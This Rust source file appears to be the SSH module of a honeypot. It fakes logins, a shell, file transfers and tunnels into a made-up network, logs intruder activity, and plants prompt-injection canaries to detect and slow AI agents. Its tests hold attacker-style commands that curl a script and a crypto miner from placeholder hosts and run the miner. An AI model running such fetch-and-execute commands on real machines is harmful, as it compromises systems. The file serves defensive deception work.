pub(crate) mod recording;
pub(crate) mod scp;
pub(crate) mod sftp;

use crate::config::WebServer;
use crate::events::EventLogger;
use crate::lures::injection::Injector;
use crate::persona;
use crate::services::ssh::recording::Recorder;
use crate::services::ssh::scp::ScpSession;
use crate::services::ssh::sftp::{SftpSession, Upload};
use crate::shell::{ExecutedCommand, Shell, ShellExtras};
use russh::keys::HashAlg;
use russh::server::{Auth, ChannelOpenHandle, Handler, Msg, Server, Session, VerifiedPublicKey};
use russh::{Channel, ChannelId, ChannelOpenFailure};
use serde_json::{Map, Value};
use std::collections::HashMap;
use std::net::{IpAddr, SocketAddr};
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

#[derive(Clone)]
pub struct SshServer {
    events: EventLogger,
    hostname: String,
    web_server: WebServer,
    injection: Option<Arc<Injector>>,
    recording_dir: Option<PathBuf>,
    extras: ShellExtras,
    /// The server's own configuration, for the SSH servers of internal
    /// hosts reached through a tunnel.
    config: Option<Arc<russh::server::Config>>,
    /// The internal host this server stands for, and its address.
    internal: Option<(String, IpAddr)>,
    /// Logins tried against the databases of internal hosts, by address.
    db_attempts: crate::services::mysql::Attempts,
}

/// Tunnels one session may have open at once.
const MAX_TUNNELS: usize = 32;
/// How long a tunnel to a service that only has a banner stays open.
const TUNNEL_LIFETIME: Duration = Duration::from_secs(60);
/// Longest one SFTP read of a bottomless file is held back.
const MAX_SFTP_DELAY: Duration = Duration::from_secs(2);

/// Longest the output of one command or piece of input is held back.
const MAX_SHELL_DELAY: Duration = Duration::from_secs(60);

impl SshServer {
    pub fn new(
        events: EventLogger,
        hostname: String,
        web_server: WebServer,
        injection: Option<Arc<Injector>>,
        recording_dir: Option<PathBuf>,
    ) -> Self {
        Self {
            events,
            hostname,
            web_server,
            injection,
            recording_dir,
            extras: ShellExtras::default(),
            config: None,
            internal: None,
            db_attempts: Arc::default(),
        }
    }

    /// Gives every shell the internal network and the games.
    pub fn with_shell_extras(mut self, extras: ShellExtras) -> Self {
        self.extras = extras;
        self
    }
}

/// A shell for a new channel, with prompt-injection canaries when enabled and
/// the peer address is known.
#[allow(clippy::too_many_arguments)]
fn new_shell(
    username: Option<&str>,
    hostname: &str,
    web_server: WebServer,
    injection: Option<&Arc<Injector>>,
    peer: Option<SocketAddr>,
    local: Option<IpAddr>,
    extras: &ShellExtras,
    internal: Option<&(String, IpAddr)>,
) -> Shell {
    let mut shell = match internal {
        Some((host, address)) => {
            Shell::new_with_web_server(username.unwrap_or("ubuntu"), host.clone(), web_server)
                .on_internal_host(hostname, *address)
        }
        None => Shell::new_with_web_server(username.unwrap_or("ubuntu"), hostname, web_server),
    };
    if let Some(local) = local.filter(|_| internal.is_none()) {
        shell = shell.with_local_address(local);
    }
    if let Some(peer) = peer {
        shell = shell.with_peer_address(peer.ip());
    }
    let shell = shell.with_extras(extras.clone());
    match (injection, peer) {
        (Some(injector), Some(peer)) => shell.with_injection(injector.clone(), peer),
        _ => shell,
    }
}

pub struct SshSession {
    events: EventLogger,
    peer: String,
    hostname: String,
    web_server: WebServer,
    injection: Option<Arc<Injector>>,
    recording_dir: Option<PathBuf>,
    extras: ShellExtras,
    local_address: Option<IpAddr>,
    peer_address: Option<SocketAddr>,
    username: Option<String>,
    password_attempts: usize,
    shells: HashMap<ChannelId, Shell>,
    sftp: HashMap<ChannelId, SftpSession>,
    scp: HashMap<ChannelId, ScpSession>,
    recordings: HashMap<ChannelId, Recorder>,
    disconnected: bool,
    /// The server this session belongs to.
    server: SshServer,
    sftp_delay: Duration,
    tunnels: Arc<tokio::sync::Semaphore>,
    /// Channels that are tunnels: what comes in on them is not for a shell.
    tunnel_channels: std::collections::HashSet<ChannelId>,
}

impl SshSession {
    fn new(
        server: &SshServer,
        peer_address: Option<SocketAddr>,
        local_address: Option<IpAddr>,
    ) -> Self {
        let peer =
            peer_address.map_or_else(|| "unknown".to_string(), |address| address.to_string());
        server.events.record("ssh_connect", &peer, None, None);
        Self {
            events: server.events.clone(),
            peer,
            hostname: server.hostname.clone(),
            web_server: server.web_server,
            injection: server.injection.clone(),
            recording_dir: server.recording_dir.clone(),
            extras: server.extras.clone(),
            local_address,
            peer_address,
            username: None,
            password_attempts: 0,
            shells: HashMap::new(),
            sftp: HashMap::new(),
            scp: HashMap::new(),
            recordings: HashMap::new(),
            disconnected: false,
            server: server.clone(),
            sftp_delay: Duration::ZERO,
            tunnels: Arc::new(tokio::sync::Semaphore::new(MAX_TUNNELS)),
            tunnel_channels: std::collections::HashSet::new(),
        }
    }

    fn ensure_shell(&mut self, channel: ChannelId) -> &mut Shell {
        self.shells.entry(channel).or_insert_with(|| {
            new_shell(
                self.username.as_deref(),
                &self.hostname,
                self.web_server,
                self.injection.as_ref(),
                self.peer_address,
                self.local_address,
                &self.extras,
                self.server.internal.as_ref(),
            )
        })
    }

    /// Waits as long as the lines a shell just ran should seem to have
    /// taken: longer for an address that has shown itself to be an agent.
    async fn hold_shell_output(&mut self, channel: ChannelId) {
        let delay = self.ensure_shell(channel).take_delay();
        if delay.is_zero() || cfg!(any(test, feature = "fuzzing")) {
            return;
        }
        let agent = self
            .peer_address
            .is_some_and(|peer| self.events.agents().is_agent(peer.ip()));
        let delay = if agent { delay * 2 } else { delay };
        tokio::time::sleep(delay.min(MAX_SHELL_DELAY)).await;
    }

    fn log_disconnect(&mut self) {
        if !self.disconnected {
            self.events
                .record("ssh_disconnect", &self.peer, self.username.as_deref(), None);
            self.disconnected = true;
        }
    }

    fn record_executed_commands(&mut self, channel: ChannelId, mode: &str) {
        let commands = self.ensure_shell(channel).take_executed();
        let channel_name = format!("{channel:?}");
        for command in commands {
            record_executed_command(
                &self.events,
                &self.peer,
                self.username.as_deref(),
                mode,
                &channel_name,
                command,
            );
        }
    }

    async fn record_session_bytes(&mut self, channel: ChannelId, input: bool, bytes: &[u8]) {
        let Some(directory) = self.recording_dir.clone() else {
            return;
        };
        if let std::collections::hash_map::Entry::Vacant(entry) = self.recordings.entry(channel) {
            match Recorder::new(&directory).await {
                Ok(recorder) => {
                    log::info!(
                        "recording SSH session channel {channel:?} to {}",
                        recorder.path().display()
                    );
                    entry.insert(recorder);
                }
                Err(error) => {
                    log::warn!("cannot create SSH session recording: {error}");
                    return;
                }
            }
        }
        if let Some(recorder) = self.recordings.get_mut(&channel) {
            let result = if input {
                recorder.input(bytes).await
            } else {
                recorder.output(bytes).await
            };
            if let Err(error) = result {
                log::warn!("cannot append SSH session recording: {error}");
                self.recordings.remove(&channel);
            }
        }
    }
}

fn record_executed_command(
    events: &EventLogger,
    peer: &str,
    username: Option<&str>,
    mode: &str,
    channel: &str,
    command: ExecutedCommand,
) {
    record_service_executed_command(events, peer, username, mode, channel, "ssh", command);
}

pub(crate) fn record_service_executed_command(
    events: &EventLogger,
    peer: &str,
    username: Option<&str>,
    mode: &str,
    channel: &str,
    service: &str,
    command: ExecutedCommand,
) {
    let mut fields = Map::from_iter([
        ("command".to_string(), Value::String(command.line.clone())),
        ("command_mode".to_string(), Value::String(mode.to_string())),
        ("cwd".to_string(), Value::String(command.cwd.clone())),
        ("exit_status".to_string(), Value::from(command.status)),
        ("channel".to_string(), Value::String(channel.to_string())),
    ]);
    fields.extend(command.fields);
    let input = match (mode, command.pasted) {
        ("exec", _) => Some("exec"),
        (_, Some(true)) => Some("pasted"),
        (_, Some(false)) => Some("typed"),
        _ => None,
    };
    if let Some(input) = input {
        fields.insert("command_input".to_string(), Value::from(input));
    }
    // A line whose output carried a payload records it, like an
    // http_request does. Only the first is recorded on the event.
    if let Some(injected) = command.injected.first() {
        fields.extend(injected.fields());
    }
    // A run of the prompt-injection command replaces ssh_command, as
    // http_injection_triggered replaces http_request.
    let kind = match command.injection_hit {
        Some(hit) => {
            fields.extend(hit);
            "ssh_injection_triggered"
        }
        None => "ssh_command",
    };
    let kind = if service == "ssh" {
        kind.to_string()
    } else {
        kind.strip_prefix("ssh")
            .map_or_else(|| kind.to_string(), |suffix| format!("{service}{suffix}"))
    };
    events.record_with(&kind, peer, username, Some(&command.line), fields);
    for download in command.downloads {
        let fields = Map::from_iter([
            ("url".to_string(), Value::String(download.url.clone())),
            (
                "download_tool".to_string(),
                Value::String(download.tool.clone()),
            ),
            (
                "output_path".to_string(),
                download
                    .output_path
                    .clone()
                    .map_or(Value::Null, Value::String),
            ),
            (
                "user_agent".to_string(),
                Value::String(download.user_agent.clone()),
            ),
            (
                "url_host".to_string(),
                download.url_host.clone().map_or(Value::Null, Value::String),
            ),
            ("command".to_string(), Value::String(command.line.clone())),
            ("cwd".to_string(), Value::String(command.cwd.clone())),
            ("channel".to_string(), Value::String(channel.to_string())),
        ]);
        events.record_with(
            &format!("{service}_download"),
            peer,
            username,
            Some(&command.line),
            fields,
        );
        crate::capture::submit(
            events,
            download,
            crate::capture::EventContext {
                service,
                peer,
                username,
                command: &command.line,
                cwd: &command.cwd,
                channel,
            },
        );
    }
    for attempt in command.exec_attempts {
        let fields = Map::from_iter([
            ("path".to_string(), Value::String(attempt.path)),
            (
                "args".to_string(),
                Value::Array(attempt.args.into_iter().map(Value::String).collect()),
            ),
            (
                "download_url".to_string(),
                attempt.download_url.map_or(Value::Null, Value::String),
            ),
            ("command".to_string(), Value::String(command.line.clone())),
            ("cwd".to_string(), Value::String(command.cwd.clone())),
            ("channel".to_string(), Value::String(channel.to_string())),
        ]);
        events.record_with(
            &format!("{service}_exec_attempt"),
            peer,
            username,
            Some(&command.line),
            fields,
        );
    }
}

fn record_uploads(
    events: &EventLogger,
    peer: &str,
    username: Option<&str>,
    channel: &str,
    uploads: Vec<Upload>,
) {
    for upload in uploads {
        let detail = upload.path.clone();
        let path = upload.path;
        events.record_with(
            "ssh_upload",
            peer,
            username,
            Some(&detail),
            Map::from_iter([
                ("path".into(), Value::String(path)),
                ("size_bytes".into(), Value::from(upload.size_bytes)),
                ("sha256".into(), Value::String(upload.sha256)),
                ("method".into(), Value::String(upload.method.into())),
                ("channel".into(), Value::String(channel.into())),
            ]),
        );
    }
}

struct PortForwardEvent<'a> {
    target_host: &'a str,
    target_port: u32,
    originator_address: &'a str,
    originator_port: u32,
    channel: &'a str,
    /// The internal host the target is, if it is one, and whether the port
    /// is open there.
    internal: Option<(&'a str, bool)>,
}

fn record_port_forward(
    events: &EventLogger,
    peer: &str,
    username: Option<&str>,
    forward: PortForwardEvent<'_>,
) {
    events.record_with(
        "ssh_port_forward",
        peer,
        username,
        Some(&format!("{}:{}", forward.target_host, forward.target_port)),
        Map::from_iter([
            (
                "target_host".into(),
                Value::String(forward.target_host.into()),
            ),
            ("target_port".into(), Value::from(forward.target_port)),
            (
                "originator_address".into(),
                Value::String(forward.originator_address.into()),
            ),
            (
                "originator_port".into(),
                Value::from(forward.originator_port),
            ),
            ("channel".into(), Value::String(forward.channel.into())),
        ])
        .into_iter()
        .chain(forward.internal.into_iter().flat_map(|(host, open)| {
            [
                ("pivot_target".to_string(), Value::from(host)),
                ("pivot_reached".to_string(), Value::Bool(open)),
                ("forward_open".to_string(), Value::Bool(open)),
            ]
        }))
        .collect(),
    );
}

pub(crate) fn weak_passwords() -> &'static [&'static str] {
    &[
        "root",
        "password",
        "123456",
        "ubuntu",
        "admin",
        "toor",
        "qwerty",
        "123456789",
    ]
}

pub(crate) fn password_accepted(password: &str, attempts: usize) -> bool {
    weak_passwords().contains(&password) || attempts >= 3
}

/// Accepts SSH connections, applying the central policy before the
/// handshake, and runs each session (what `Server::run_on_socket` does).
pub async fn serve(
    server: &mut SshServer,
    config: Arc<russh::server::Config>,
    listener: tokio::net::TcpListener,
) -> std::io::Result<()> {
    let bound_address = listener.local_addr()?;
    server.config = Some(config.clone());
    loop {
        let (stream, peer) = listener.accept().await?;
        let Some(stream) = crate::central::admit(&server.events, "ssh", stream, peer) else {
            continue;
        };
        if config.nodelay {
            let _ = stream.set_nodelay(true);
        }
        let local = stream
            .local_addr()
            .map_or(bound_address.ip(), |address| address.ip());
        let handler = server.new_client_with_local(Some(peer), Some(local));
        let config = config.clone();
        tokio::spawn(async move {
            match russh::server::run_stream(config, stream, handler).await {
                Ok(session) => {
                    if let Err(error) = session.await {
                        log::debug!("SSH session from {peer} ended: {error}");
                    }
                }
                Err(error) => log::debug!("SSH handshake from {peer} failed: {error}"),
            }
        });
    }
}

/// What an internal host's port does with a tunnel opened to it: the SSH
/// port is another fake SSH server, the database port the fake database,
/// and the rest say what their service would and hang up.
async fn serve_tunnel(
    server: SshServer,
    network: Arc<crate::lures::pivot::Network>,
    host: crate::lures::pivot::Host,
    port: u16,
    peer: Option<SocketAddr>,
    channel: Channel<Msg>,
) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mut stream = channel.into_stream();
    match (port, server.config.clone(), peer) {
        (22, Some(config), _) => {
            let mut inner = server.clone();
            inner.internal = Some((host.name.clone(), IpAddr::V4(host.address)));
            let handler = SshSession::new(&inner, peer, None);
            if let Ok(session) = russh::server::run_stream(config, stream, handler).await {
                let _ = session.await;
            }
        }
        (3306, _, Some(peer)) => {
            let trail = server.extras.trail.as_ref();
            let extras = crate::services::mysql::DbExtras {
                passwords: trail
                    .map_or_else(Vec::new, |trail| trail.db_password_candidates(&host.name)),
                handover: trail
                    .map_or_else(Vec::new, |trail| trail.handover(&host.name, Some(&network))),
                seed_name: Some(host.name.clone()),
            };
            let _ = crate::services::mysql::handle_client(
                stream,
                peer,
                server.events.clone(),
                host.name.clone(),
                3306,
                server.db_attempts.clone(),
                Arc::new(extras),
            )
            .await;
        }
        (8200, _, Some(peer))
            if host.name.starts_with("vault")
                && server
                    .extras
                    .decoys
                    .as_ref()
                    .is_some_and(|decoys| decoys.has("vault")) =>
        {
            let decoys = server.extras.decoys.clone().expect("checked above");
            let settings = crate::services::web::WebSettings::for_decoy(
                server.events.clone(),
                server.hostname.clone(),
                server.web_server,
                decoys,
                crate::services::web::Mode::Vault(host.name.clone()),
                server.extras.clone(),
            );
            let _ = tokio::time::timeout(
                TUNNEL_LIFETIME * 10,
                crate::services::web::handle_connection(stream, peer, settings, false, None),
            )
            .await;
        }
        _ => {
            let _ = tokio::time::timeout(TUNNEL_LIFETIME, async {
                stream
                    .write_all(network.banner(&host, port).as_bytes())
                    .await?;
                let mut input = [0u8; 4096];
                let length = stream.read(&mut input).await?;
                stream
                    .write_all(network.reply(&host, port, &input[..length]).as_bytes())
                    .await?;
                stream.shutdown().await
            })
            .await;
        }
    }
}

impl Server for SshServer {
    type Handler = SshSession;

    fn new_client(&mut self, peer: Option<SocketAddr>) -> Self::Handler {
        SshSession::new(self, peer, None)
    }

    fn handle_session_error(&mut self, error: <Self::Handler as Handler>::Error) {
        log::debug!("SSH session ended: {error}");
    }
}

impl SshServer {
    fn new_client_with_local(
        &mut self,
        peer: Option<SocketAddr>,
        local: Option<IpAddr>,
    ) -> SshSession {
        SshSession::new(self, peer, local)
    }
}

impl Handler for SshSession {
    type Error = russh::Error;

    async fn auth_password(&mut self, user: &str, password: &str) -> Result<Auth, Self::Error> {
        persona::jitter().await;
        self.password_attempts += 1;
        // Root does not log in to the internal hosts: it is earned there.
        let accepted = password_accepted(password, self.password_attempts)
            && !(user == "root" && self.server.internal.is_some() && self.extras.trail.is_some());
        let detail = format!("password={password} accepted={accepted}");
        let fields = Map::from_iter([
            ("password".to_string(), Value::String(password.to_string())),
            ("accepted".to_string(), Value::Bool(accepted)),
        ]);
        self.events.record_with(
            "auth_password",
            &self.peer,
            Some(user),
            Some(&detail),
            fields,
        );
        if accepted {
            self.username = Some(user.to_string());
            Ok(Auth::Accept)
        } else {
            Ok(Auth::reject())
        }
    }

    async fn auth_publickey(
        &mut self,
        user: &str,
        key: VerifiedPublicKey<'_>,
    ) -> Result<Auth, Self::Error> {
        persona::jitter().await;
        let fingerprint = key.public_key.fingerprint(HashAlg::Sha256).to_string();
        let fields = Map::from_iter([
            (
                "fingerprint".to_string(),
                Value::String(fingerprint.clone()),
            ),
            (
                "key_algorithm".to_string(),
                Value::String(key.public_key.algorithm().to_string()),
            ),
            ("accepted".to_string(), Value::Bool(true)),
        ]);
        self.events.record_with(
            "auth_publickey",
            &self.peer,
            Some(user),
            Some(&fingerprint),
            fields,
        );
        self.username = Some(user.to_string());
        Ok(Auth::Accept)
    }

    async fn channel_open_session(
        &mut self,
        channel: Channel<Msg>,
        reply: ChannelOpenHandle,
        _session: &mut Session,
    ) -> Result<(), Self::Error> {
        self.shells.insert(
            channel.id(),
            new_shell(
                self.username.as_deref(),
                &self.hostname,
                self.web_server,
                self.injection.as_ref(),
                self.peer_address,
                self.local_address,
                &self.extras,
                self.server.internal.as_ref(),
            ),
        );
        let _ = reply.accept().await;
        Ok(())
    }

    async fn pty_request(
        &mut self,
        channel: ChannelId,
        _term: &str,
        _col_width: u32,
        _row_height: u32,
        _pix_width: u32,
        _pix_height: u32,
        _modes: &[(russh::Pty, u32)],
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        session.channel_success(channel)?;
        Ok(())
    }

    async fn shell_request(
        &mut self,
        channel: ChannelId,
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        let shell = self.ensure_shell(channel);
        let greeting = shell.greeting();
        if let Some(injected) = shell.take_motd_injection() {
            self.events.record_with(
                "ssh_injection_served",
                &self.peer,
                self.username.as_deref(),
                None,
                Map::from_iter(injected.fields()),
            );
        }
        session.channel_success(channel)?;
        self.record_session_bytes(channel, false, greeting.as_bytes())
            .await;
        session.data(channel, greeting.into_bytes())?;
        Ok(())
    }

    async fn exec_request(
        &mut self,
        channel: ChannelId,
        data: &[u8],
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        let command = String::from_utf8_lossy(data).trim().to_string();
        self.record_session_bytes(channel, true, format!("{command}\n").as_bytes())
            .await;
        let tokens: Vec<_> = command.split_whitespace().collect();
        if tokens.first() == Some(&"scp")
            && let Some(target_index) = tokens.iter().position(|token| *token == "-t")
            && let Some(target) = tokens.get(target_index + 1)
        {
            let root = self.ensure_shell(channel).transfer_resolve(target);
            self.scp.insert(channel, ScpSession::new(root));
            session.channel_success(channel)?;
            session.data(channel, vec![0])?;
            return Ok(());
        }
        let result = self.ensure_shell(channel).run_line(&command);
        self.record_executed_commands(channel, "exec");
        session.channel_success(channel)?;
        self.hold_shell_output(channel).await;
        if !result.text.is_empty() {
            self.record_session_bytes(channel, false, result.text.as_bytes())
                .await;
            session.data(channel, result.text.into_bytes())?;
        }
        session.exit_status_request(channel, result.status)?;
        session.close(channel)?;
        Ok(())
    }

    async fn data(
        &mut self,
        channel: ChannelId,
        data: &[u8],
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        if self.tunnel_channels.contains(&channel) {
            return Ok(());
        }
        if self.sftp.contains_key(&channel) {
            self.ensure_shell(channel);
            let (response, uploads) = {
                let (shells, sftp_channels) = (&mut self.shells, &mut self.sftp);
                let Some(shell) = shells.get_mut(&channel) else {
                    return Ok(());
                };
                let Some(sftp) = sftp_channels.get_mut(&channel) else {
                    return Ok(());
                };
                let response = sftp.feed(data, shell).unwrap_or_else(|error| {
                    log::debug!("SFTP channel {channel:?} rejected malformed packet: {error}");
                    Vec::new()
                });
                self.sftp_delay = sftp.take_delay();
                for path in sftp.take_loot_opened() {
                    self.events.record_with(
                        "ssh_loot_transfer",
                        &self.peer,
                        self.username.as_deref(),
                        Some(&path),
                        Map::from_iter([("path".to_string(), Value::from(path.as_str()))]),
                    );
                }
                (response, sftp.take_uploads())
            };
            record_uploads(
                &self.events,
                &self.peer,
                self.username.as_deref(),
                &format!("{channel:?}"),
                uploads,
            );
            let delay = std::mem::take(&mut self.sftp_delay);
            if !delay.is_zero() && !cfg!(any(test, feature = "fuzzing")) {
                tokio::time::sleep(delay.min(MAX_SFTP_DELAY)).await;
            }
            if !response.is_empty() {
                session.data(channel, response)?;
            }
            return Ok(());
        }
        if self.scp.contains_key(&channel) {
            self.ensure_shell(channel);
            let (response, uploads) = {
                let (shells, scp_channels) = (&mut self.shells, &mut self.scp);
                let Some(shell) = shells.get_mut(&channel) else {
                    return Ok(());
                };
                let Some(scp) = scp_channels.get_mut(&channel) else {
                    return Ok(());
                };
                let response = scp.feed(data, shell).unwrap_or_else(|error| {
                    log::debug!("SCP channel {channel:?} rejected malformed packet: {error}");
                    Vec::new()
                });
                (response, scp.take_uploads())
            };
            record_uploads(
                &self.events,
                &self.peer,
                self.username.as_deref(),
                &format!("{channel:?}"),
                uploads,
            );
            if !response.is_empty() {
                session.data(channel, response)?;
            }
            return Ok(());
        }
        self.record_session_bytes(channel, true, data).await;
        let (response, ended) = self.ensure_shell(channel).handle_input(data);
        self.record_executed_commands(channel, "interactive");
        self.hold_shell_output(channel).await;
        if !response.is_empty() {
            self.record_session_bytes(channel, false, &response).await;
            session.data(channel, response)?;
        }
        if ended {
            session.exit_status_request(channel, 0)?;
            session.close(channel)?;
        }
        Ok(())
    }

    async fn subsystem_request(
        &mut self,
        channel: ChannelId,
        name: &str,
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        if name != "sftp" {
            session.channel_failure(channel)?;
            return Ok(());
        }
        self.sftp.insert(channel, SftpSession::default());
        session.channel_success(channel)?;
        Ok(())
    }

    async fn channel_open_direct_tcpip(
        &mut self,
        channel: Channel<Msg>,
        host_to_connect: &str,
        port_to_connect: u32,
        originator_address: &str,
        originator_port: u32,
        reply: ChannelOpenHandle,
        _session: &mut Session,
    ) -> Result<(), Self::Error> {
        // A tunnel reaches the hosts of the made-up network and nothing
        // else; from one of those hosts it reaches nothing at all.
        let network = self
            .extras
            .network
            .clone()
            .filter(|_| self.server.internal.is_none());
        let host = network
            .as_ref()
            .and_then(|network| network.resolve(host_to_connect));
        let port = u16::try_from(port_to_connect).unwrap_or(0);
        let open = match (&network, &host) {
            (Some(network), Some(host)) => network.open_ports(host).contains(&port),
            _ => false,
        };
        record_port_forward(
            &self.events,
            &self.peer,
            self.username.as_deref(),
            PortForwardEvent {
                target_host: host_to_connect,
                target_port: port_to_connect,
                originator_address,
                originator_port,
                channel: &format!("{:?}", channel.id()),
                internal: host.as_ref().map(|host| (host.name.as_str(), open)),
            },
        );
        let (Some(network), Some(host)) = (network, host) else {
            reply
                .reject(ChannelOpenFailure::AdministrativelyProhibited)
                .await;
            return Ok(());
        };
        let Ok(permit) = self.tunnels.clone().try_acquire_owned() else {
            reply.reject(ChannelOpenFailure::ResourceShortage).await;
            return Ok(());
        };
        if self.tunnel_channels.len() >= 4096 {
            self.tunnel_channels.clear();
        }
        self.tunnel_channels.insert(channel.id());
        let server = self.server.clone();
        let peer = self.peer_address;
        let wait = network.latency(&host) / 8;
        tokio::spawn(async move {
            let _permit = permit;
            if !cfg!(any(test, feature = "fuzzing")) {
                tokio::time::sleep(wait).await;
            }
            if !open {
                reply.reject(ChannelOpenFailure::ConnectFailed).await;
                return;
            }
            let _ = reply.accept().await;
            serve_tunnel(server, network, host, port, peer, channel).await;
        });
        Ok(())
    }

    async fn tcpip_forward(
        &mut self,
        address: &str,
        port: &mut u32,
        _session: &mut Session,
    ) -> Result<bool, Self::Error> {
        self.events.record_with(
            "ssh_remote_forward",
            &self.peer,
            self.username.as_deref(),
            Some(&format!("{address}:{port}")),
            Map::from_iter([
                ("address".into(), Value::String(address.into())),
                ("port".into(), Value::from(*port)),
            ]),
        );
        Ok(false)
    }

    async fn window_change_request(
        &mut self,
        channel: ChannelId,
        _col_width: u32,
        _row_height: u32,
        _pix_width: u32,
        _pix_height: u32,
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        session.channel_success(channel)?;
        Ok(())
    }

    async fn channel_close(
        &mut self,
        channel: ChannelId,
        _session: &mut Session,
    ) -> Result<(), Self::Error> {
        self.shells.remove(&channel);
        self.sftp.remove(&channel);
        self.scp.remove(&channel);
        self.recordings.remove(&channel);
        // A tunnel closing is not the session ending.
        if !self.tunnel_channels.remove(&channel) && self.shells.is_empty() {
            self.log_disconnect();
        }
        Ok(())
    }
}

impl Drop for SshSession {
    fn drop(&mut self) {
        self.log_disconnect();
    }
}

#[cfg(test)]
mod tests {
    use super::{password_accepted, record_executed_command, record_port_forward, record_uploads};
    use crate::config::{LogFormat, WebServer};
    use crate::events::EventLogger;
    use crate::shell::Shell;
    use serde_json::Value;
    use std::sync::atomic::{AtomicUsize, Ordering};

    static NEXT_EVENT_FILE: AtomicUsize = AtomicUsize::new(0);

    #[test]
    fn weak_passwords_and_third_attempt_are_accepted() {
        assert!(password_accepted("ubuntu", 1));
        assert!(!password_accepted("not-a-weak-password", 1));
        assert!(!password_accepted("not-a-weak-password", 2));
        assert!(password_accepted("not-a-weak-password", 3));
    }

    #[test]
    fn download_requests_emit_structured_ssh_download_events() {
        let path = std::env::temp_dir().join(format!(
            "owl-ssh-download-{}-{}.jsonl",
            std::process::id(),
            NEXT_EVENT_FILE.fetch_add(1, Ordering::Relaxed)
        ));
        let _ = std::fs::remove_file(&path);
        let events =
            EventLogger::new(Some(&path), LogFormat::Vector, "sensor".into(), None, None).unwrap();
        let mut shell = Shell::new_with_web_server("root", "sensor", WebServer::Nginx);
        let _ = shell.run_line(
            "curl -s -A agent/1.0 -o /tmp/agent.sh https://downloads.example.test/agent.sh",
        );
        let _ = shell.run_line("curl -s -o /tmp/miner https://downloads.example.test/miner");
        let _ = shell.run_line("/tmp/miner --pool pool.example:3333");
        for command in shell.take_executed() {
            record_executed_command(
                &events,
                "203.0.113.8:2222",
                Some("root"),
                "exec",
                "ChannelId(1)",
                command,
            );
        }

        let contents = std::fs::read_to_string(&path).unwrap();
        let events: Vec<Value> = contents
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect();
        let download = events
            .iter()
            .find(|event| event["event_type"] == "ssh_download")
            .expect("a download event is recorded");
        assert_eq!(download["url"], "https://downloads.example.test/agent.sh");
        assert_eq!(download["download_tool"], "curl");
        assert_eq!(download["url_host"], "downloads.example.test");
        assert_eq!(download["output_path"], "/tmp/agent.sh");
        assert_eq!(download["user_agent"], "agent/1.0");
        assert_eq!(download["channel"], "ChannelId(1)");
        assert_eq!(download["cwd"], "/root");
        let command = events
            .iter()
            .find(|event| event["event_type"] == "ssh_command")
            .expect("the shell command is recorded");
        assert_eq!(command["command_mode"], "exec");
        let attempt = events
            .iter()
            .find(|event| event["event_type"] == "ssh_exec_attempt")
            .expect("an executable launch is recorded");
        assert_eq!(attempt["path"], "/tmp/miner");
        assert_eq!(attempt["args"][0], "--pool");
        assert_eq!(
            attempt["download_url"],
            "https://downloads.example.test/miner"
        );
        assert_eq!(attempt["channel"], "ChannelId(1)");
        let _ = std::fs::remove_file(path);
    }

    #[test]
    fn upload_and_forward_events_include_hash_and_requested_target() {
        let path = std::env::temp_dir().join(format!(
            "owl-ssh-upload-{}-{}.jsonl",
            std::process::id(),
            NEXT_EVENT_FILE.fetch_add(1, Ordering::Relaxed)
        ));
        let _ = std::fs::remove_file(&path);
        let events =
            EventLogger::new(Some(&path), LogFormat::Vector, "sensor".into(), None, None).unwrap();
        record_uploads(
            &events,
            "203.0.113.8:2222",
            Some("root"),
            "ChannelId(1)",
            vec![crate::services::ssh::sftp::Upload {
                path: "/home/root/miner".into(),
                size_bytes: 10,
                sha256: "a".repeat(64),
                method: "sftp",
            }],
        );
        record_port_forward(
            &events,
            "203.0.113.8:2222",
            Some("root"),
            super::PortForwardEvent {
                target_host: "pool.example.test",
                target_port: 3333,
                originator_address: "203.0.113.8",
                originator_port: 49152,
                channel: "ChannelId(2)",
                internal: None,
            },
        );
        let contents = std::fs::read_to_string(&path).unwrap();
        let events: Vec<Value> = contents
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect();
        let upload = events
            .iter()
            .find(|event| event["event_type"] == "ssh_upload")
            .unwrap();
        assert_eq!(upload["size_bytes"], 10);
        assert_eq!(upload["sha256"].as_str().unwrap().len(), 64);
        assert_eq!(upload["method"], "sftp");
        let forward = events
            .iter()
            .find(|event| event["event_type"] == "ssh_port_forward")
            .unwrap();
        assert_eq!(forward["target_host"], "pool.example.test");
        assert_eq!(forward["target_port"], 3333);
        assert_eq!(forward["originator_port"], 49152);
        let _ = std::fs::remove_file(path);
    }
}
